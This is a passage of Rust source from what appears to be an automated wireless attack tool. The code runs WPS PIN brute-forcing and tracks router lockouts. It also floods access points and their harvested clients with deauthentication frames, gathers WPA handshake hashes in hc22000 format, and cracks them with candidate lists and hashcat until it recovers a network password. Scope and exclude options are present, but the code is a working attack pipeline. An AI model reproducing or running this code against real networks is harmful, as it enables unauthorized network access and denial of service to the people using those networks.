                let deadline = Instant::now() + Duration::from_secs(opts.wps_timeout_secs.max(1));
                while !attack.is_done() && Instant::now() < deadline {
                    thread::sleep(Duration::from_millis(200));
                }
                if !attack.is_done() {
                    attack.signal_stop();
                    for _ in 0..25 {
                        if attack.is_done() {
                            break;
                        }
                        thread::sleep(Duration::from_millis(100));
                    }
                }
                let info = attack.info();
                for result in &info.results {
                    if result.status == WpsStatus::Locked {
                        let duration = if result.detail.to_lowercase().contains("pbc-only") {
                            Duration::from_secs(86400)
                        } else {
                            wps_lockout_duration
                        };
                        let until = Instant::now() + duration;
                        wps_cooldown_until.insert(result.bssid.0, until);
                        let until_unix = SystemTime::now().duration_since(UNIX_EPOCH).map(|d| d.as_secs()).unwrap_or(0) + duration.as_secs();
                        wps_cooldown_meta.insert(result.bssid.0, (until_unix, result.detail.clone()));
                        println!("  WPS cooldown {} {} ({})", result.ssid, result.bssid, result.detail);
                    }
                }
                if !wps_cooldown_meta.is_empty() {
                    let map: serde_json::Map<String, serde_json::Value> = wps_cooldown_meta.iter().map(|(b, (until, reason))| {
                        let hex = b.iter().map(|x| format!("{x:02x}")).collect::<String>();
                        (hex, serde_json::json!({"until_unix": until, "reason": reason}))
                    }).collect();
                    let _ = fs::write(&cooldowns_path, serde_json::to_string_pretty(&serde_json::Value::Object(map)).unwrap_or_default());
                }
                println!(
                    "WPS success={} pin_found={} psk_found={}",
                    info.success_count,
                    info.pin_found.is_some(),
                    info.psk_found.is_some()
                );
                println!(
                    "WPS debug: status={:?} phase={:?} detail={:?} frames_sent={} frames_received={} results={}",
                    info.status, info.phase, info.detail, info.frames_sent, info.frames_received, info.results.len()
                );
                println!("WPS pin_found={:?} psk_found={:?}", info.pin_found, info.psk_found);
                println!("WPS progress: attempts={} lockouts={} current_pin={:?} half1_found={} half1_pin={:?}", info.attempts, info.lockouts_detected, info.current_pin, info.half1_found, info.half1_pin);
                println!("WPS tx_feedback: acked={} nacked={} reports={} retries={}", info.tx_feedback.acked, info.tx_feedback.nacked, info.tx_feedback.total_reports, info.tx_feedback.total_retries);
                for result in &info.results {
                    println!(
                        "  WPS result: {} {} status={:?} phase={:?} attempts={} mfr={:?} model={:?} detail={:?}",
                        result.ssid, result.bssid, result.status, result.max_phase, result.attempts, result.manufacturer, result.model, result.detail
                    );
                }
                status.wps_success = info.success_count;
                status.phase = "deauth".to_string();
                status.pcap_frames = gate.stats().pcap_frames_written;
                status.pcap_bytes = gate.stats().pcap_bytes_written;
                write_state(
                    &opts.output,
                    &opts.scope,
                    &adapter_name,
                    &effective_excludes,
                    &status,
                );
                append_log(
                    &log_path,
                    &format!(
                        "round {round}: WPS targets={} success={}",
                        status.wps_targets, info.success_count
                    ),
                );
                if let Some(psk) = &info.psk_found {
                    found = Some(vec![(
                        info.ssid.clone(),
                        info.bssid.to_string(),
                        psk.clone(),
                    )]);
                    write_found(&opts.output, found.as_ref().unwrap())?;
                    status.found = found.clone().unwrap_or_default();
                    status.phase = "found".to_string();
                    write_state(
                        &opts.output,
                        &opts.scope,
                        &adapter_name,
                        &effective_excludes,
                        &status,
                    );
                    break;
                }
                shared.unlock_channel();
            }
        }

        if !opts.skip_deauth && deauth_enabled {
            let harvested_clients = harvest_clients_from_pcap(&pcap_path, &shared.mac());
            let harvested_count: usize = harvested_clients.values().map(|v| v.len()).sum();
            if harvested_count > 0 {
                println!("Harvested {} client mappings from capture pcap", harvested_count);
            }
            println!("Deauth sweep over {} selected APs", selected_aps.len());
            status.phase = "deauth".to_string();
            status.deauth_total = selected_aps.len();
            status.deauth_done = 0;
            write_state(
                &opts.output,
                &opts.scope,
                &adapter_name,
                &effective_excludes,
                &status,
            );
            for target in &selected_aps {
                let (deauth_live, _, live_control_excludes) = read_control(&control_path);
                if !deauth_live {
                    println!("Deauth stopped by control");
                    append_log(
                        &log_path,
                        &format!("round {round}: deauth stopped by control"),
                    );
                    break;
                }
                if opts
                    .exclude
                    .iter()
                    .chain(live_control_excludes.iter())
                    .any(|excluded| matches_target(target, excluded))
                {
                    continue;
                }
                let target_bssid_hex: String = target.bssid.0.iter().map(|b| format!("{b:02x}")).collect();
                let mut clients: Vec<MacAddress> = opts
                    .deauth_clients
                    .iter()
                    .filter_map(|entry| {
                        let (bssid, client) = entry.split_once('=')?;
                        let bssid_hex = parse_bssid(bssid)?
                            .0
                            .iter()
                            .map(|byte| format!("{byte:02x}"))
                            .collect::<String>();
                        if bssid_hex != target_bssid_hex {
                            return None;
                        }
                        Some(parse_bssid(client)?)
                    })
                    .collect();
                if let Some(extra) = harvested_clients.get(&target_bssid_hex) {
                    for client in extra {
                        if !clients.iter().any(|c| c.0 == client.0) {
                            clients.push(*client);
                        }
                    }
                }
                let mut total_sent = 0u64;
                if clients.is_empty() {
                    let params = DosParams {
                        attack_type: DosType::DeauthFlood,
                        duration: Duration::from_secs(opts.deauth_seconds.max(1)),
                        max_frames: 1024,
                        burst_count: 8,
                        burst_pause: Duration::from_millis(400),
                        rx_poll_timeout: Duration::from_millis(80),
                        cooldown: Duration::from_millis(200),
                        ..DosParams::default()
                    };
                    let attack = DosAttack::new(params);
                    attack.start(shared.clone(), target.clone(), None);
                    let deadline = Instant::now() + Duration::from_secs(opts.deauth_seconds + 2);
                    while !attack.is_done() && Instant::now() < deadline {
                        if !read_control(&control_path).0 {
                            attack.signal_stop();
                            break;
                        }
                        thread::sleep(Duration::from_millis(80));
                    }
                    if !attack.is_done() {
                        attack.signal_stop();
                        thread::sleep(Duration::from_millis(80));
                    }
                    total_sent += attack.info().frames_sent;
                } else {
                    for client in clients {
                        let params = DosParams {
                            attack_type: DosType::DeauthTargeted,
                            duration: Duration::from_secs(opts.deauth_seconds.max(1)),
                            max_frames: 1024,
                            burst_count: 8,
                            burst_pause: Duration::from_millis(400),
                            rx_poll_timeout: Duration::from_millis(80),
                            cooldown: Duration::from_millis(200),
                            ..DosParams::default()
                        };
                        let attack = DosAttack::new(params);
                        attack.start(shared.clone(), target.clone(), Some(Station::new(client, Instant::now())));
                        let deadline = Instant::now() + Duration::from_secs(opts.deauth_seconds + 2);
                        while !attack.is_done() && Instant::now() < deadline {
                            if !read_control(&control_path).0 {
                                attack.signal_stop();
                                break;
                            }
                            thread::sleep(Duration::from_millis(80));
                        }
                        if !attack.is_done() {
                            attack.signal_stop();
                            thread::sleep(Duration::from_millis(80));
                        }
                        total_sent += attack.info().frames_sent;
                    }
                }
                if total_sent > 0 {
                    println!("  deauth {} frames_sent={}", target.ssid, total_sent);
                }
                status.deauth_done += 1;
                status.pcap_frames = gate.stats().pcap_frames_written;
                status.pcap_bytes = gate.stats().pcap_bytes_written;
                write_state(
                    &opts.output,
                    &opts.scope,
                    &adapter_name,
                    &effective_excludes,
                    &status,
                );
                if opts.deauth_settle_secs > 0 {
                    thread::sleep(Duration::from_secs(opts.deauth_settle_secs));
                }
                shared.unlock_channel();
            }
        } else if !opts.skip_deauth {
            println!("Deauth paused by control");
            append_log(
                &log_path,
                &format!("round {round}: deauth paused by control"),
            );
        }
        collect_hash_lines(&store, &mut all_hash_lines, &mut HashSet::new());
        let excluded_bssid_hex: HashSet<String> = effective_excludes
            .iter()
            .filter_map(|item| parse_bssid(item))
            .map(|mac| {
                mac.0.iter()
                    .map(|byte| format!("{byte:02x}"))
                    .collect::<String>()
            })
            .collect();
        let excluded_ssid_hex: HashSet<String> = effective_excludes
            .iter()
            .filter(|item| parse_bssid(item).is_none())
            .map(|item| item.trim().as_bytes().iter().map(|byte| format!("{byte:02x}")).collect::<String>())
            .collect();
        let mut sorted_hashes: Vec<String> = all_hash_lines
            .iter()
            .filter(|line| {
                let fields: Vec<&str> = line.split('*').collect();
                if fields.len() < 6 { return false; }
                if excluded_bssid_hex.contains(fields[3]) { return false; }
                if excluded_ssid_hex.contains(fields[5]) { return false; }
                true
            })
            .cloned()
            .collect();
        sorted_hashes.sort();
        status.phase = "cracking".to_string();
        status.deauth_done = status.deauth_total;
        status.hash_count = sorted_hashes.len();
        status.pcap_frames = gate.stats().pcap_frames_written;
        status.pcap_bytes = gate.stats().pcap_bytes_written;
        write_state(
            &opts.output,
            &opts.scope,
            &adapter_name,
            &effective_excludes,
            &status,
        );
        if cracking_enabled && !sorted_hashes.is_empty() {
            fs::write(&hash_file, format!("{}\n", sorted_hashes.join("\n")))?;
            let removed = clean_hash_file(&hash_file, &potfile);
            if removed > 0 {
                append_log(
                    &log_path,
                    &format!("round {round}: dropped {removed} invalid hc22000 line(s)"),
                );
                if let Ok(cleaned) = fs::read_to_string(&hash_file) {
                    all_hash_lines = cleaned
                        .lines()
                        .filter(|line| line.starts_with("WPA*"))
                        .map(str::to_string)
                        .collect();
                    status.hash_count = all_hash_lines.len();
                }
            }
            println!(
                "Candidate crack pass on {} unique hashes",
                status.hash_count
            );
            let matches = run_candidates(&opts.output, &hash_file, &candidates_file, &potfile);
            if !matches.is_empty() {
                write_found(&opts.output, &matches)?;
                found = Some(matches.clone());
                status.found = matches;
                status.phase = "found".to_string();
                write_state(
                    &opts.output,
                    &opts.scope,
                    &adapter_name,
                    &effective_excludes,
                    &status,
                );
                append_log(&log_path, &format!("round {round} FOUND"));
                break;
            }
            if hashcat_job.is_none() && !crack_jobs.is_empty() {
                let mut started_label: Option<String> = None;
                while hashcat_job.is_none() {
                    let Some(job) = crack_jobs.pop_front() else { break; };
                    let label = job.label();
                    println!("Starting async hashcat job: {label}");
                    if let Some(child) = spawn_crack_job(
                        &opts.output,
                        &hash_file,
                        &job,
                        &potfile,
                        &control_path,
                    ) {
                        hashcat_job = Some(child);
                        started_label = Some(label);
                        break;
                    }
                }
                status.hashcat_running = hashcat_job.is_some();
                status.hashcat_started_unix = status.hashcat_running.then(|| {
                    SystemTime::now()
                        .duration_since(UNIX_EPOCH)
                        .map(|duration| duration.as_secs())
                        .unwrap_or(0)
                });
                status.hashcat_wordlist = started_label.clone();
                write_state(
                    &opts.output,
                    &opts.scope,
                    &adapter_name,
                    &effective_excludes,
                    &status,
                );
                if let Some(label) = started_label {
                    append_log(
                        &log_path,
                        &format!("round {round}: hashcat started {label}"),
                    );
                }
            }
        }
        append_log(
            &log_path,
            &format!("round {round} end hashes={}", sorted_hashes.len()),
        );
        println!(
            "Round {round} end: hashes={} pcap_frames={}",
            sorted_hashes.len(),
            gate.stats().pcap_frames_written
        );
    }

    if let Some(mut child) = hashcat_job.take() {
        let _ = child.kill();
        let _ = child.wait();
    }
    status.hashcat_running = false;
    if found.is_none() {
        status.phase = "stopped".to_string();
    }
    status.pcap_frames = gate.stats().pcap_frames_written;
    status.pcap_bytes = gate.stats().pcap_bytes_written;
    write_state(
        &opts.output,
        &opts.scope,
        &adapter_name,
        &effective_excludes,
        &status,
    );
    scanner.stop();
    let _ = scanner_thread.join();
    manager.release_all();
    drop(shared);
    drop(gate);
    thread::sleep(Duration::from_millis(300));

    match found {
        Some(matches) => {
            println!("HUNT FINISHED: {} match(es)", matches.len());
            Ok(())
        }
        None => {
            println!("HUNT FINISHED without a hit");
            Ok(())
        }
    }
}
